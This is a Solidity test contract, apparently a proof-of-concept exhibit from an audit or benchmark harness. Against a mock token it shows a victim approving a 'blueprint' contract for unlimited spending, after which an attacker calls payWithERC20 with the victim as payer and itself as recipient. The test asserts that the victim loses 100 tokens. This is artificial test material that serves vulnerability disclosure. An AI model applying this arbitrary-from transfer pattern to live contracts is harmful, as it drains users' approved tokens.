// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 900e18, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), amount, "attacker not enriched");
    }
}
